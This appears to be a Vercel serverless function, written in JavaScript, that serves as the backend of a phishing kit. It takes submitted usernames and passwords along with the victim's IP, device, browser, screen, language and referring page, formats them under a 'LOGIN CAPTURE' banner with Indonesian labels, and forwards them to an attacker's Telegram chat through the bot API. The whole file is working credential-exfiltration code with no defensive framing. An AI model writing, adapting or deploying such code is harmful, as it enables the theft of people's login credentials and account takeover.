// language: JavaScript, file: api/send.js, runtime: Vercel serverless
export default async function handler(req, res) {
  if (req.method !== 'POST') return res.status(405).json({ error: 'method' });

  const b = req.body || {};
  const user = b.user;
  if (!user) return res.status(400).json({ error: 'missing_user' });

  const token = process.env.TG_TOKEN;
  const chat  = process.env.TG_CHAT;
  if (!token || !chat) return res.status(500).json({ error: 'env' });

  const ua = b.ua || 'unknown';
  const ip = b.ip || req.headers['x-forwarded-for'] || req.headers['x-real-ip'] || 'unknown';

  const now = new Date();
  const wib = new Date(now.getTime() + 7 * 3600 * 1000);
  const ts = wib.toISOString().replace('T', ' ').slice(0, 19);

  const device = detectDevice(ua);
  const browser = detectBrowser(ua);

  const lines = [
    "📥 LOGIN CAPTURE",
    "────────────────",
    "👤 User    : " + user,
    "🔑 Pass    : " + (b.pass || '-'),
    "🌐 IP      : " + ip,
    "🕐 Waktu   : " + ts + " WIB",
    "📱 Device  : " + device,
    "🧭 Browser : " + browser,
    "📐 Layar   : " + (b.screen || '-'),
    "🌍 Bahasa  : " + (b.lang || '-'),
    "🔗 Referer : " + (b.ref || '-'),
    "📄 Halaman : " + (b.path || '-'),
    "────────────────",
    "📱 UA: " + ua
  ];

  const tg = await fetch("https://api.telegram.org/bot" + token + "/sendMessage", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chat,
      text: lines.join("\n"),
      disable_web_page_preview: true
    })
  });

  if (!tg.ok) return res.status(502).json({ error: 'telegram' });
  return res.status(200).json({ ok: true });
}

function detectDevice(ua) {
  if (/android/i.test(ua)) {
    const m = ua.match(/Android\s([\d.]+)/);
    return "Android" + (m ? " " + m[1] : "");
  }
  if (/iPhone|iPad|iPod/i.test(ua)) return "iOS";
  if (/Windows/i.test(ua)) return "Windows";
  if (/Mac OS X/i.test(ua)) return "macOS";
  if (/Linux/i.test(ua)) return "Linux";
  return "Unknown";
}

function detectBrowser(ua) {
  if (/Edg\//.test(ua)) return "Edge";
  if (/OPR\//.test(ua)) return "Opera";
  if (/Chrome\//.test(ua) && !/Edg\//.test(ua)) return "Chrome";
  if (/Firefox\//.test(ua)) return "Firefox";
  if (/Safari\//.test(ua) && !/Chrome\//.test(ua)) return "Safari";
  return "Unknown";
}
